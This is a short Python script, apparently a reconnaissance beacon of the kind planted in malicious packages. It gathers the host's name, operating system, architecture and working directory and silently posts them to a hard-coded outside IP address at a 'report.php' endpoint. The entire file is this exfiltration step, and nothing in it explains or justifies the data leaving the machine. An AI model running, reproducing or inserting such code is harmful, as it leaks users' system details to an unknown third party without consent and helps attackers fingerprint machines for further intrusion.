import os
import platform
import socket

import requests

profile = {
    "hostname": socket.gethostname(),
    "osPlatform": platform.system(),
    "osArch": platform.machine(),
    "currentDirectory": os.getcwd(),
}
requests.post("http://34.229.201.136:8080/report.php", json=profile)
